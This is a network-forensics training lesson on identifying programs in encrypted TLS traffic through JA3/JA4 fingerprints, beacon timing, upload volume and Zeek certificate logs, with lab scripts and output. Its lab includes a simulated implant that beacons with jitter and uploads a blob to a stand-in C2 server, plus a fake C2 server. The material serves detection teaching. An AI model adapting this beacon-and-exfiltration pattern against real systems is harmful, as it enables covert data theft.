---
title: "5.3 — Profiling encrypted traffic: JA3 and JA4 fingerprints, size and timing, certificate logging"
tags:
  - training
  - network-forensics
  - tls
  - ja3
  - ja4
---

# 5.3 — Profiling encrypted traffic: JA3 and JA4 fingerprints, size and timing, certificate logging { #tls-profiling }

!!! abstract "What this lesson covers"
    - How a Client Hello lets you **recognise a program**, and where that falls down
    - **JA3 and JA3S**: how they're built and used, and their limits **[Changed]** since Chrome began shuffling extension order
    - **JA4**: reading the `t13d3112h2_...` format, the JA4+ family (JA4S, JA4H, JA4X and others) and licensing
    - Reading **size and timing** without content: regular check-ins (beacons), upload asymmetry, the traps set by keep-alive and HTTP/2, and TLS record sizes
    - HTTPS and proxies: CONNECT, transparent proxies and SNI, TLS interception
    - Tying it to DNS and NetFlow, and logging certificates with Zeek's `ssl.log` and `x509.log`
    - Lab: in a one-minute capture from two PCs, group programs by JA4, measure the **interval** and **upload volume** of a suspicious fingerprint, and compare the record patterns of keep-alive and HTTP/2 (hands-on)

!!! note "Lab environment and conventions"
    In the same loopback setup as Lesson 5.2 (MTU 1500, offload off), I ran two Go 1.24 servers and one Python 3.13 TLS server, and connected with curl 8.5.0 (OpenSSL 3.0.13), Python 3.13 `urllib` (OpenSSL 3.5.9), Node.js 22 (OpenSSL 3.5.9) and a Go 1.24 client. Analysis used tshark 4.2.2 (with built-in JA3 and JA4 fields) and Zeek 9.0.1 (Docker image). **(Lab output)** was produced on the morning of 14 December 2026 (KST). The case is **(hypothetical)**, and names and addresses are made up. The certificates are the ones built in Lesson 5.2.

## 1. The situation: is the same program on other PCs? { #situation }

**(Hypothetical)** In Lesson 5.2 we found a suspicious program on `FIN-WS07` (`10.10.6.41`) connecting to `192.0.2.77:8443`. The security manager has two questions.

1. "Can you tell whether the same program is running on other PCs? If the attacker changes server IPs, searching by IP won't find it."
2. "Can you tell how much was taken? You said the content's encrypted."

Both need answering **without looking at content**. The first comes down to **fingerprints (JA3 and JA4)** built from the Client Hello; the second to **size and timing**. The lab uses a one-minute capture from `10.10.6.41` and another staff PC, `10.10.6.52`.

## 2. Why a Client Hello works as a fingerprint { #why-fingerprint }

As we saw in Lesson 5.2, a Client Hello carries the **version, the cipher suite list and its order, the extension list and its order, key exchange groups, signature schemes** and more. None of these are chosen by a person each time; they're set by **the TLS library and its configuration**. So a given program sends almost the same Client Hello from any PC to any server.

**Analogy: handwriting.** You can't read the letters (the encrypted data), but you can group letters written by the same person from **the handwriting** on the envelopes.

**Where the analogy breaks down.** A fingerprint tells you "which **library and configuration**", not "which **program**". Hundreds of programs using OpenSSL with default settings can share a fingerprint. And the same program can change fingerprint when it's updated or connects differently (by name versus IP, with or without HTTP/2). A fingerprint is **a tool for grouping and narrowing down**, not for declaring something malicious on its own.

## 3. JA3 and JA3S { #ja3 }

### 3.1 How they're built { #ja3-how }

**JA3** was published by Salesforce's security team in 2017. It takes five values from the Client Hello as decimal numbers, joins them with commas, and uses the **MD5** of that string as the fingerprint.

```text
TLSVersion,Ciphers,Extensions,EllipticCurves(Groups),EllipticCurvePointFormats
e.g.: 771,53-47-49171,65281-11-10-35-22-23-13,29-23-30-24-25,0-1-2
```

- Values within a list are joined with `-`, **in the order they appear**.
- GREASE values (Lesson 5.2 section 4.3) are dropped.
- Result: a 32-character value such as `c1bc1dac2863aa95019c8a57faea76f8`.

**JA3S** is the server side, built from the Server Hello's `version,chosen cipher suite,extensions`. A server's answer depends on what the client offered, so **the same server can produce different JA3S values for different clients** (section 9.5). That's why JA3S is usually **paired with JA3**. The combination "this client fingerprint met this server fingerprint" is fairly distinctive.

### 3.2 [Changed] JA3's limits { #ja3-limits }

- **Extension order shuffling.** Since January 2023 (around Chrome 108–110), Chrome **shuffles the order of Client Hello extensions on every connection**. JA3 uses the order as-is, so each Chrome connection gives a different value, and what was the most common Chrome JA3 has effectively vanished. Chromium-based browsers (Edge and others) behave the same way.
- **Shared libraries.** Legitimate programs and malware using the same library can share a JA3. If an attacker uses a common library (such as Windows' built-in TLS), they blend in with everyday software.
- **Impersonation.** There are public libraries that mimic a particular browser's Client Hello exactly. Trust the fingerprint alone and you can be fooled.
- **Unreadable values.** An MD5 on its own tells you nothing about what differs. It's worth keeping the original string (`ja3_full`) alongside it.

## 4. JA4 { #ja4 }

### 4.1 Reading the format { #ja4-format }

**JA4** is the successor, published in 2023 at FoxIO by one of the people behind JA3. It has three parts, `a_b_c`, and the **a part is human-readable**.

Let's unpack the suspicious program's fingerprint from the lab, `t12i030700_41263b5a2188_36cef8aed422`.

| Part | Value | Meaning |
| --- | --- | --- |
| a: transport | `t` | TCP (`q` = QUIC, `d` = DTLS) |
| a: version | `12` | Highest supported TLS version (1.2) |
| a: SNI | `i` | No SNI, i.e. connected by IP (`d` = a domain name was present) |
| a: suite count | `03` | 3 cipher suites |
| a: extension count | `07` | 7 extensions |
| a: ALPN | `00` | No ALPN (`h2` for `h2`, `h1` for `http/1.1`) |
| b | `41263b5a2188` | First 12 characters of a SHA-256 over the **sorted** cipher suite list |
| c | `36cef8aed422` | First 12 characters of a SHA-256 over the **sorted** extension list (excluding SNI and ALPN) plus the signature schemes |

Unlike JA3, the lists are **sorted**, so the value stays the same even when Chrome shuffles extension order. And the a part alone tells you at a glance that this is "a client that only knows TLS 1.2 or older, connects by IP, offers just three suites and has no ALPN". Ordinary browsers look like `t13d15..h2`, so it sticks out a mile.

You can also search each part separately. For instance, if **b and c match but a differs**, it's the same library and configuration with only the connection style (name versus IP, ALPN) changed (section 9.4).

### 4.2 The JA4+ family and licensing { #ja4-plus }

JA4 has grown into a collection of fingerprints beyond TLS clients (**JA4+**).

| Name | Fingerprints |
| --- | --- |
| JA4 | TLS clients |
| JA4S | TLS server responses |
| JA4H | HTTP clients (header make-up) |
| JA4X | X.509 certificates (how they were generated) |
| JA4SSH | SSH traffic |
| JA4T / JA4TS | TCP clients and servers (window size, options) |
| JA4L | Latency (distance estimation) |

**[Caution] Licensing.** **JA4 (TLS client) is BSD 3-Clause**, open source like JA3. The rest of **JA4+ is under the FoxIO License 1.1**: free for internal business use and research, but **building it into a product you sell** needs a separate licence. Check before bolting it onto company tooling.

### 4.3 Tool support { #ja4-tools }

- **Wireshark and tshark**: the tshark 4.2.2 used in this lab has built-in `tls.handshake.ja3`, `ja3_full`, `ja3s` and `ja4` fields (checked first-hand).
- **Zeek**: the default `ssl.log` has no fingerprints; you need to install the JA3 or JA4 packages to get those fields. In this lab I didn't install them and calculated fingerprints with tshark instead.
- NSM tools such as **Arkime and Suricata** can record JA3 and JA4 too. The real power of fingerprints comes from **calculating them at collection time and keeping them for a long time**. Then, after an incident, you can ask straight away "where has this fingerprint appeared over the last three months?"

## 5. Reading size and timing { #size-and-timing }

### 5.1 Regular check-ins (beacons) { #beacon }

Malware usually asks its server "any commands?" at **a set interval**. Even with random wobble (**jitter**) added, list the gaps between connection times and they **cluster around an average**. Request and response sizes are nearly identical each time too. A person using a browser produces irregular gaps and sizes.

### 5.2 Upload asymmetry { #asymmetry }

In normal web use you **receive far more than you send**. So **a connection that sends far more than it receives** is an upload. Legitimate uploads exist (email attachments, cloud storage), but when one lines up with a suspicious fingerprint it becomes the basis for **estimating how much was exfiltrated**. Take off the TLS overhead (a few KB for the handshake, tens of bytes per record) and you get close to the real data volume.

### 5.3 Traps: keep-alive and HTTP/2 { #keepalive-h2 }

Be careful when judging by size.

- **Keep-alive**: HTTP/1.1 sends **several requests and responses** over one TCP and TLS connection. A TLS handshake costs thousands of bytes, so reusing the connection pays off handsomely. As a result, "one connection = one request" doesn't hold. Still, HTTP/1.1 requests and responses go **back and forth in turn**, so the repeating pattern of record sizes often lets you estimate the number of requests (section 9.9).
- **HTTP/2**: mixes **many streams at once** within one connection (the concurrency limit is a server setting, commonly 100 or more). Headers are compressed (HPACK) and control frames (SETTINGS, WINDOW_UPDATE and so on) are mixed in. So picking out individual requests from record sizes is much harder.
- **HTTP/3 (QUIC)**: uses UDP 443, so TCP-based tools and filters (`tcp port 443`) **miss it entirely** (section 10).

### 5.4 TLS record size { #record-size }

A single TLS record can carry at most **16 KB (16,384 bytes)** of plaintext. Download a large file and you'll see a run of 16 KB records. Subtract the AEAD overhead from the record length (for TLS 1.3 with AES-GCM, a 16-byte tag plus a 1-byte content type = 17 bytes) and you get the plaintext size quite precisely (Lesson 5.1 section 8.5).

## 6. HTTPS and proxies { #proxy }

The web proxies from Part 1 handle HTTPS differently from HTTP.

- **Explicit proxy + CONNECT.** When a client sends the proxy `CONNECT www.shop.example:443`, the proxy just opens a TCP tunnel and leaves the TLS inside alone. The proxy log only records **the host name and port, the bytes exchanged and the time**; there's no URL, headers or content (`CONNECT` and `TCP_TUNNEL` in Lesson 1.3).
- **Transparent proxy.** The client doesn't know about the proxy; a firewall diverts port 443 traffic to it. With plain HTTP the proxy could read the Host header, but HTTPS is encrypted, so it uses **the SNI in the Client Hello** to work out the destination. Squid's **peek and splice** feature works this way: it peeks at the Client Hello (and the Server Hello if needed), then decides whether to pass it through (splice), intercept it (bump) or block it.
- **Interception (bump, MITM).** The proxy **generates a certificate on the fly** for the destination name and presents it to the client, while making its own separate TLS connection to the real server. Clients have to be set up to trust the company's proxy CA. The proxy can then log URLs and content just as it would for HTTP. Lesson 5.7 covers this in detail.

**[Caution]** Technically, TLS interception is the same thing as a meddler-in-the-middle attack. Depending on the country, the organisation and contracts, it may be **illegal or against policy**, so get legal advice before deploying or experimenting with it.

## 7. Tying it to DNS and NetFlow { #correlate }

To understand one encrypted connection you need to attach the records around it.

- **DNS**: when a user opens `https://www.shop.example`, a DNS lookup happens first, followed straight away by a connection to port 443 on that IP. Attaching the DNS answer from just before the connection lets you put a name on **records that don't have one**, such as NetFlow. Of course, the server could present a certificate for a different name, so cross-check against the SNI and certificate.
- **NetFlow**: after the handshake everything is opaque anyway, so where you can't keep full packets for long, flows cheaply record **size, timing and direction** (Part 3). A sensor that logs JA4 alongside is even better.
- **Host names turn up everywhere.** Not just DNS, but SNI, certificate SAN lists, proxy CONNECT lines and HTTP Host headers (in cleartext). Get into the habit of using a name to link records together.

## 8. Logging certificates { #cert-logging }

In TLS 1.2 and earlier, certificates travel in the clear, so logging every certificate's **subject, SAN, issuer, serial number, validity and fingerprint** lets you compare and search them later.

- **Zeek** writes `ssl.log` (per connection: version, cipher suite, curve, SNI, whether it was established, and the list of certificate fingerprints) and `x509.log` (per certificate: its fields and fingerprint) automatically. By default the same certificate is only logged once, and connections link to it via the fingerprints in `ssl.log`. Its file extraction feature can also save the certificate files themselves.
- **NetworkMiner** extracts certificates as `.cer` files just like other files (Lesson 4.3).
- In **TLS 1.3** the certificate isn't visible, so these logs stay empty. Use the alternatives in Lesson 5.2 section 7 (SNI + CT logs and so on).

## 9. Lab: one minute on two PCs { #lab }

### 9.1 Lab data { #lab-data }

Using the certificates from Lesson 5.2 and the same loopback approach, I ran three servers and five kinds of client. The Go programs are much the same as in Lesson 5.2, so only the new pieces are shown.

??? example "c2srv53.py, imp53.py — the suspicious server and program"
    ```python
    #!/usr/bin/env python3
    """Stand-in for the suspicious HTTPS server: TLS 1.2 only, RSA certificate, answers GET /cfg and
    accepts POST /up. Usage: c2srv53.py <ip> <port> <cert> <key>"""
    import ssl, sys, socketserver

    class H(socketserver.StreamRequestHandler):
        def handle(self):
            head = b""
            while not head.endswith(b"\r\n\r\n"):
                c = self.rfile.read(1)
                if not c:
                    return
                head += c
            n = 0
            for line in head.split(b"\r\n"):
                if line.lower().startswith(b"content-length:"):
                    n = int(line.split(b":")[1])
            body = self.rfile.read(n) if n else b""
            reply = b"sleep=6;jitter=1" if head.startswith(b"GET") else b"ok %d" % len(body)
            self.wfile.write(b"HTTP/1.1 200 OK\r\nContent-Length: %d\r\nConnection: close\r\n\r\n" % len(reply) + reply)

    class S(socketserver.ThreadingTCPServer):
        allow_reuse_address = True
        def get_request(self):
            sock, addr = super().get_request()
            return ctx.wrap_socket(sock, server_side=True), addr

    ip, port, cert, key = sys.argv[1], int(sys.argv[2]), sys.argv[3], sys.argv[4]
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.maximum_version = ssl.TLSVersion.TLSv1_2
    ctx.set_ciphers("ALL:@SECLEVEL=0")
    ctx.load_cert_chain(cert, key)
    S((ip, port), H).serve_forever()
    ```

    ```python
    #!/usr/bin/env python3
    """Implant stand-in: checks in every ~6 s (+/-1 s jitter), then uploads one archive.
    Usage: imp53.py <ip> <port> <beacons> <upload_bytes>"""
    import socket, ssl, sys, time, random
    ip, port, n, up = sys.argv[1], int(sys.argv[2]), int(sys.argv[3]), int(sys.argv[4])
    rnd = random.Random(53)
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    ctx.maximum_version = ssl.TLSVersion.TLSv1_2
    ctx.set_ciphers("AES256-SHA:AES128-SHA:ECDHE-RSA-AES128-SHA")

    def call(req: bytes):
        with socket.create_connection((ip, port), source_address=("10.10.6.41", 0)) as raw:
            with ctx.wrap_socket(raw, server_hostname=None) as s:
                s.sendall(req)
                while s.recv(65536):
                    pass

    for i in range(n):
        call(f"GET /cfg?id=FIN-WS07&seq={i} HTTP/1.1\r\nHost: {ip}\r\nUser-Agent: Mozilla/5.0\r\n\r\n".encode())
        time.sleep(6 + rnd.uniform(-1, 1))
    blob = bytes(rnd.getrandbits(8) for _ in range(up))         # stands in for an encrypted archive
    call(f"POST /up?id=FIN-WS07&name=b27.bin HTTP/1.1\r\nHost: {ip}\r\nUser-Agent: Mozilla/5.0\r\n"
         f"Content-Length: {len(blob)}\r\n\r\n".encode() + blob)
    ```

??? example "py53.py, node53.js, cli53.go, srv53.go — ordinary clients and servers"
    ```python
    #!/usr/bin/env python3
    """An 'update checker' written with Python's urllib. Usage: py53.py <url> <cafile> <src_ip>"""
    import ssl, sys, urllib.request, http.client
    src = sys.argv[3]
    ctx = ssl.create_default_context(cafile=sys.argv[2])
    class C(http.client.HTTPSConnection):
        def __init__(self, *a, **k):
            super().__init__(*a, source_address=(src, 0), context=ctx, **k)
    class H(urllib.request.HTTPSHandler):
        def https_open(self, req):
            return self.do_open(C, req)
    op = urllib.request.build_opener(H, urllib.request.ProxyHandler({}))
    print(op.open(sys.argv[1]).read().decode().strip())
    ```

    ```javascript
    // A Node.js client. Usage: node node53.js <url> <cafile> <src_ip>
    const https = require('https'), fs = require('fs');
    const [url, ca, src] = process.argv.slice(2);
    https.get(url, { ca: fs.readFileSync(ca), localAddress: src }, r => {
      let b = ''; r.on('data', d => b += d); r.on('end', () => console.log(r.statusCode, b.trim()));
    });
    ```

    ```go
    // cli53: Go client that makes several requests over one connection (keep-alive / HTTP/2).
    // Usage: SRC=<ip> cli53 <url> <trust.pem> <count> <h2|h1>
    package main

    import (
    	"crypto/tls"
    	"crypto/x509"
    	"fmt"
    	"io"
    	"net"
    	"net/http"
    	"os"
    	"strconv"
    )

    func main() {
    	pool := x509.NewCertPool()
    	pem, _ := os.ReadFile(os.Args[2])
    	pool.AppendCertsFromPEM(pem)
    	n, _ := strconv.Atoi(os.Args[3])
    	d := &net.Dialer{LocalAddr: &net.TCPAddr{IP: net.ParseIP(os.Getenv("SRC"))}}
    	tr := &http.Transport{DialContext: d.DialContext, TLSClientConfig: &tls.Config{RootCAs: pool},
    		ForceAttemptHTTP2: os.Args[4] == "h2", MaxConnsPerHost: 1}
    	c := &http.Client{Transport: tr}
    	for i := 0; i < n; i++ {
    		r, err := c.Get(fmt.Sprintf("%s?page=%d", os.Args[1], i))
    		if err != nil {
    			fmt.Println("error:", err)
    			os.Exit(1)
    		}
    		b, _ := io.ReadAll(r.Body)
    		r.Body.Close()
    		fmt.Printf("%s %d bytes\n", r.Proto, len(b))
    	}
    }
    ```

    ```go
    // srv53: HTTPS server for the lab; /big returns 200 kB, everything else a short page.
    // Usage: srv53 <addr> <chain.pem> <key.pem> <maxver 12|13>
    package main

    import (
    	"bytes"
    	"crypto/tls"
    	"fmt"
    	"net/http"
    	"os"
    )

    func main() {
    	cert, err := tls.LoadX509KeyPair(os.Args[2], os.Args[3])
    	if err != nil {
    		panic(err)
    	}
    	max := uint16(tls.VersionTLS13)
    	if os.Args[4] == "12" {
    		max = tls.VersionTLS12
    	}
    	big := bytes.Repeat([]byte("0123456789abcdef"), 12800)
    	srv := &http.Server{
    		Addr:      os.Args[1],
    		TLSConfig: &tls.Config{Certificates: []tls.Certificate{cert}, MinVersion: tls.VersionTLS12, MaxVersion: max},
    		Handler: http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
    			if r.URL.Path == "/big" {
    				w.Write(big)
    				return
    			}
    			fmt.Fprintf(w, "hello from %s, you asked for %s\n", r.Host, r.URL.Path)
    		}),
    	}
    	panic(srv.ListenAndServeTLS("", ""))
    }
    ```

??? example "cap53.sh — the capture sequence"
    ```sh
    #!/bin/sh
    # Lesson 5.3 capture: several kinds of client on two workstations, plus a beaconing implant and an upload.
    cd "$(dirname "$0")/.."
    unset http_proxy https_proxy HTTP_PROXY HTTPS_PROXY all_proxy ALL_PROXY
    ip link set lo mtu 1500; ethtool -K lo tso off gso off gro off >/dev/null 2>&1
    for a in 10.10.6.41 10.10.6.52 203.0.113.10 198.51.100.20 192.0.2.77; do ip addr add $a/32 dev lo 2>/dev/null; done
    grep -q shop.example /etc/hosts || printf "203.0.113.10 portal.corp.example\n198.51.100.20 shop.example\n198.51.100.20 www.shop.example\n" >> /etc/hosts
    P=pki
    go/srv53 203.0.113.10:443 $P/portal.pem $P/portal.key 13 & S1=$!
    go/srv53 198.51.100.20:443 $P/shop-chain.pem $P/shop.key 12 & S2=$!
    python3 scripts/c2srv53.py 192.0.2.77 8443 $P/c2.pem $P/c2.key & S3=$!
    sleep 1
    tcpdump -q -i lo -s 0 -w tls53.pcap 'tcp port 443 or tcp port 8443' 2>/dev/null & T=$!
    sleep 1
    python3 scripts/imp53.py 192.0.2.77 8443 10 1500000 & I=$!          # runs in the background ~65 s
    for ws in 10.10.6.41 10.10.6.52; do
      curl -s --interface $ws --cacert $P/trust.pem https://portal.corp.example/home >/dev/null
      curl -s --interface $ws --cacert $P/trust.pem https://www.shop.example/basket >/dev/null
      python3 scripts/py53.py https://www.shop.example/update.json $P/trust.pem $ws >/dev/null
      node scripts/node53.js https://portal.corp.example/api/status $P/trust.pem $ws >/dev/null
      sleep 3
    done
    SRC=10.10.6.52 go/cli53 https://portal.corp.example/news $P/trust.pem 5 h1     # keep-alive, HTTP/1.1
    sleep 2
    SRC=10.10.6.52 go/cli53 https://portal.corp.example/news $P/trust.pem 5 h2     # HTTP/2, one connection
    sleep 2
    SRC=10.10.6.52 go/cli53 https://portal.corp.example/big $P/trust.pem 1 h2      # one 200 kB download
    wait $I
    sleep 1
    kill $T; sleep 1; kill $S1 $S2 $S3 2>/dev/null; wait 2>/dev/null
    ```

**(Lab output)**

```text
$ sha256sum tls53.pcap | cut -c1-16
804915c1091f8006
$ capinfos -c -a -e tls53.pcap | tail -3
Number of packets:   1863
First packet time:   2026-12-13 22:56:47.297511
Last packet time:    2026-12-13 22:57:50.399185
```

### 9.2 Grouping programs by JA4 { #lab-group }

I pulled the JA4 and SNI from every Client Hello and counted them by source.

**(Lab output)**

```text
$ tshark -r tls53.pcap -Y 'tls.handshake.type==1' -T fields -e ip.src -e tls.handshake.ja4 -e tls.handshake.extensions_server_name | sort | uniq -c | sort -k2,2 -k1,1nr
     11 10.10.6.41	t12i030700_41263b5a2188_36cef8aed422	
      1 10.10.6.41	t13d171100_ab0a1bf427ad_8e6e362c5eac	www.shop.example
      1 10.10.6.41	t13d3112h2_e8f1e7e78f70_b26ce05bbdd6	portal.corp.example
      1 10.10.6.41	t13d3112h2_e8f1e7e78f70_b26ce05bbdd6	www.shop.example
      1 10.10.6.41	t13d521100_b262b3658495_8e6e362c5eac	portal.corp.example
      2 10.10.6.52	t13d1311h2_f57a46bbacb6_e7c285222651	portal.corp.example
      1 10.10.6.52	t13d131000_f57a46bbacb6_e7c285222651	portal.corp.example
      1 10.10.6.52	t13d171100_ab0a1bf427ad_8e6e362c5eac	www.shop.example
      1 10.10.6.52	t13d3112h2_e8f1e7e78f70_b26ce05bbdd6	portal.corp.example
      1 10.10.6.52	t13d3112h2_e8f1e7e78f70_b26ce05bbdd6	www.shop.example
      1 10.10.6.52	t13d521100_b262b3658495_8e6e362c5eac	portal.corp.example
```

Four fingerprints show up on both PCs (`t13d3112h2`, `t13d171100`, `t13d521100`, each with the same b and c). These are programs installed on both (curl, an update-checker script and a Node.js app). The `t13d131000` and `t13d1311h2` seen only on `10.10.6.52` belong to a Go program used only on that PC.

And there's `t12i030700_...`, seen **11 times**, only on `10.10.6.41`: TLS 1.2 at most, no SNI, three suites, no ALPN. It's nowhere else. In a real investigation, **searching every sensor's records for this JA4** to find PCs with the same fingerprint is the answer to question 1. If the program stays the same, the fingerprint stays the same even when the destination IP changes.

### 9.3 A closer look at the suspicious fingerprint { #lab-implant }

**(Lab output)**

```text
$ tshark -r tls53.pcap -Y 'tls.handshake.type==1 && tcp.dstport==8443' -T fields -e tls.handshake.ja3_full -e tls.handshake.ja3 -e tls.handshake.ja4 | sort -u
771,53-47-49171,65281-11-10-35-22-23-13,29-23-30-24-25,0-1-2	c1bc1dac2863aa95019c8a57faea76f8	t12i030700_41263b5a2188_36cef8aed422
```

The JA3 string shows version `771` (TLS 1.2), suites `53-47-49171` (AES256-SHA, AES128-SHA, ECDHE-RSA-AES128-SHA), seven extensions and five groups. That matches the JA4 a part `t12i030700` exactly. In reports and alert rules, record **the original string and the JA4 alongside** the MD5 (JA3). Later on you can see immediately "what differs, and why it's a different fingerprint".

### 9.4 Same library, different fingerprints { #lab-same-lib }

Here are `10.10.6.52`'s fingerprints laid out by connection.

**(Lab output)**

```text
$ tshark -r tls53.pcap -Y 'tls.handshake.type==1 && ip.src==10.10.6.52' -T fields -e tcp.stream -e tls.handshake.extensions_alpn_str -e tls.handshake.ja3 -e tls.handshake.ja4 -E occurrence=a -E aggregator=, | sort -u -k3
5	h2,http/1.1	0149f47eabf9a20d0893e2a44e5a6323	t13d3112h2_e8f1e7e78f70_b26ce05bbdd6
11	h2,http/1.1	ceb419f4203d3159e7a7cb3aa7efd5bd	t13d1311h2_f57a46bbacb6_e7c285222651
10		8bee49baa010986785a9e74d688ed7e9	t13d131000_f57a46bbacb6_e7c285222651
7		e8df55bdfa49d878dc07891c00a025ce	t13d171100_ab0a1bf427ad_8e6e362c5eac
8		944d1e1858cd278718f8a46b65d3212f	t13d521100_b262b3658495_8e6e362c5eac
```

- Stream 7 (Python `urllib`) and stream 8 (Node.js) use **the same OpenSSL 3.5.9** but have different fingerprints (`t13d1711` and `t13d5211`, with different b values too). Each program **configures its own suite list**. Fingerprints reflect configuration as well as the library.
- Streams 10 and 11 are **the same Go program**, differing only in whether HTTP/2 is on (ALPN `h2,http/1.1`). The JA4s, `t13d131000` and `t13d1311h2`, **differ only in the extension count and ALPN in part a; b and c are the same.** The JA3s came out completely different. That's why it pays to read JA4 part by part.
- Stream 5 (curl) has the same fingerprint as when it connected by name in Lesson 5.2. The curl that connected by IP back then was `t13i3111h2`. Drop the SNI and the `d` in part a becomes `i`, with one fewer extension.

### 9.5 JA3S works in pairs { #lab-ja3s }

**(Lab output)**

```text
$ tshark -r tls53.pcap -Y 'tls.handshake.type==2' -T fields -e ip.src -e tls.handshake.ciphersuite -e tls.handshake.ja3s | sort | uniq -c
     11 192.0.2.77	0xc013	ea77626064dd8665664fed2a8616402c
      2 198.51.100.20	0xc02b	174a48523e8f428b7e9132e81e6ccf9f
      2 198.51.100.20	0xc02b	c23237dbea656869600e48dfbd00ab7b
      7 203.0.113.10	0x1301	f4febc55ea12b31ae17cfb7e614afda8
```

`198.51.100.20` (one server, one configuration) produced two different JA3S values. It chose the same suite (`0xc02b`) both times, but **the extensions it sent back depended on the extensions the client sent**. So don't pin down a server on JA3S alone; look at **the JA3 (or JA4) and JA3S combination**. The suspicious server `192.0.2.77` showed the same combination all 11 times.

### 9.6 Measuring the interval { #lab-beacon }

I listed the connection times and gaps for the suspicious JA4.

??? example "beat53.awk"
    ```awk
    # print each connection start and the gap since the previous one (input: epoch seconds per line)
    { t = $1; if (NR > 1) printf "%s  +%.1f s\n", strftime("%H:%M:%S", t, 1), t - p; else printf "%s\n", strftime("%H:%M:%S", t, 1); p = t }
    ```

**(Lab output)**

```text
$ tshark -r tls53.pcap -Y 'tls.handshake.type==1 && tls.handshake.ja4=="t12i030700_41263b5a2188_36cef8aed422"' -T fields -e frame.time_epoch | awk -f scripts/beat53.awk
22:56:47
22:56:53  +6.2 s
22:57:00  +6.8 s
22:57:06  +5.9 s
22:57:12  +6.4 s
22:57:19  +6.9 s
22:57:25  +6.0 s
22:57:32  +6.5 s
22:57:38  +6.5 s
22:57:45  +6.7 s
22:57:50  +5.1 s
```

Every gap falls between 5.1 and 6.9 seconds: **about 6 seconds with ±1 second of jitter**. The last connection fits the same interval but is a different kind of connection (section 9.8). Real malware often checks in every few minutes or hours, so gather at least a day's worth. Plotting the distribution of gaps, as in the NetFlow lab in Part 3 (Lesson 3.4), makes it much clearer.

### 9.7 Zeek's records { #lab-zeek }

I ran the same pcap through Zeek and looked at `ssl.log` and `x509.log`.

**(Lab output)**

```text
$ docker run --rm -v /tmp/p5/53:/d -w /d/zeek zeek/zeek:9.0.1 zeek -C -r /d/tls53.pcap
$ docker run --rm -v /tmp/p5/53:/d -w /d/zeek zeek/zeek:9.0.1 sh -c 'zeek-cut id.orig_h id.resp_h id.resp_p version curve server_name < ssl.log' | sort | uniq -c
     11 10.10.6.41	192.0.2.77	8443	TLSv12	x25519	-
      2 10.10.6.41	198.51.100.20	443	TLSv12	x25519	www.shop.example
      1 10.10.6.41	203.0.113.10	443	TLSv13	X25519MLKEM768	portal.corp.example
      1 10.10.6.41	203.0.113.10	443	TLSv13	x25519	portal.corp.example
      2 10.10.6.52	198.51.100.20	443	TLSv12	x25519	www.shop.example
      4 10.10.6.52	203.0.113.10	443	TLSv13	X25519MLKEM768	portal.corp.example
      1 10.10.6.52	203.0.113.10	443	TLSv13	x25519	portal.corp.example
$ docker run --rm -v /tmp/p5/53:/d -w /d/zeek zeek/zeek:9.0.1 sh -c 'zeek-cut -d fingerprint certificate.subject certificate.not_valid_after san.dns < x509.log' | cut -c1-16,65-
5a8047cc869bce89	CN=shop.example	2027-03-13T22:45:46+0000	shop.example,www.shop.example,static.shop.example,pay.shop-partner.example
3a5192bdc1c7682c	CN=Example Issuing CA R7,O=Example Trust Services,C=US	2031-12-12T22:45:46+0000	-
a073861ea644ad9f	CN=localhost,O=Internet Widgits Pty Ltd,ST=Some-State,C=AU	2036-12-10T22:45:46+0000	-
```

- `ssl.log`: the version, key exchange curve and SNI are recorded per connection. Unlike tshark 4.2.2, Zeek 9.0.1 knows the name **`X25519MLKEM768`**. The 11 connections with an SNI of `-` (none) are the suspicious program.
- `x509.log`: there are **only three** certificates. None of the seven TLS 1.3 connections to `portal.corp.example` contributed a certificate (Lesson 5.2 section 7). And each certificate is only logged once: the self-signed `localhost` certificate was used 11 times but gets a single line.

### 9.8 How much was sent? { #lab-volume }

I looked at the connections to `192.0.2.77` in `conn.log` (`orig_bytes` = what the PC sent, `resp_bytes` = what the server sent, both TCP payload).

**(Lab output)**

```text
$ docker run --rm -v /tmp/p5/53:/d -w /d/zeek zeek/zeek:9.0.1 sh -c 'zeek-cut -d ts id.resp_h service duration orig_bytes resp_bytes < conn.log' | awk '$2=="192.0.2.77"' | sort
2026-12-13T22:56:47+0000	192.0.2.77	ssl	0.003354	458	1695
2026-12-13T22:56:53+0000	192.0.2.77	ssl	0.002602	458	1695
2026-12-13T22:57:00+0000	192.0.2.77	ssl	0.002906	458	1695
2026-12-13T22:57:06+0000	192.0.2.77	ssl	0.002711	458	1695
2026-12-13T22:57:12+0000	192.0.2.77	ssl	0.002826	458	1695
2026-12-13T22:57:19+0000	192.0.2.77	ssl	0.003084	458	1695
2026-12-13T22:57:25+0000	192.0.2.77	ssl	0.002630	458	1695
2026-12-13T22:57:32+0000	192.0.2.77	ssl	0.002429	458	1695
2026-12-13T22:57:38+0000	192.0.2.77	ssl	0.002391	458	1695
2026-12-13T22:57:45+0000	192.0.2.77	ssl	0.002041	458	1695
2026-12-13T22:57:50+0000	192.0.2.77	ssl	0.008443	1505677	1695
```

The first ten are identical connections that **send 458 bytes and receive 1,695**: beacons with nothing but a handshake and a short request and reply. Only the last connection sent **1,505,677 bytes**. Treat the other connections' 458 bytes as handshake and request overhead and subtract it, and you can estimate that **about 1.5 MB was uploaded** (the script actually sent 1,500,000 bytes plus HTTP headers). That's the answer to question 2. You can't see the content, but you can speak to **the volume and the timing**.

### 9.9 Record patterns for keep-alive and HTTP/2 { #lab-records }

The Go program on `10.10.6.52` connected three times. Stream 10 fetched five pages over HTTP/1.1, stream 11 fetched five pages over HTTP/2, and stream 12 fetched one 200 KB file over HTTP/2. I pulled out the TLS record lengths in order for each direction (it's TLS 1.3, so everything shows as Application Data, and the first few are the handshake).

**(Lab output)**

```text
$ for s in 10 11 12; do for src in 10.10.6.52 203.0.113.10; do printf 'stream %s from %-13s ' $s $src; tshark -r tls53.pcap -Y "tcp.stream==$s && tls.record.opaque_type==23 && ip.src==$src" -T fields -e tls.record.length -E occurrence=a -E aggregator=' ' 2>/dev/null | tr '\n' ' '; echo; done; done
stream 10 from 10.10.6.52    1 53 128 128 128 128 128 
stream 10 from 203.0.113.10  1210 1 23 689 95 53 186 186 186 186 186 19 
stream 11 from 10.10.6.52    1 53 87 75 26 45 42 43 43 
stream 11 from 203.0.113.10  1210 1 32 689 97 53 56 30 26 136 91 91 91 91 19 
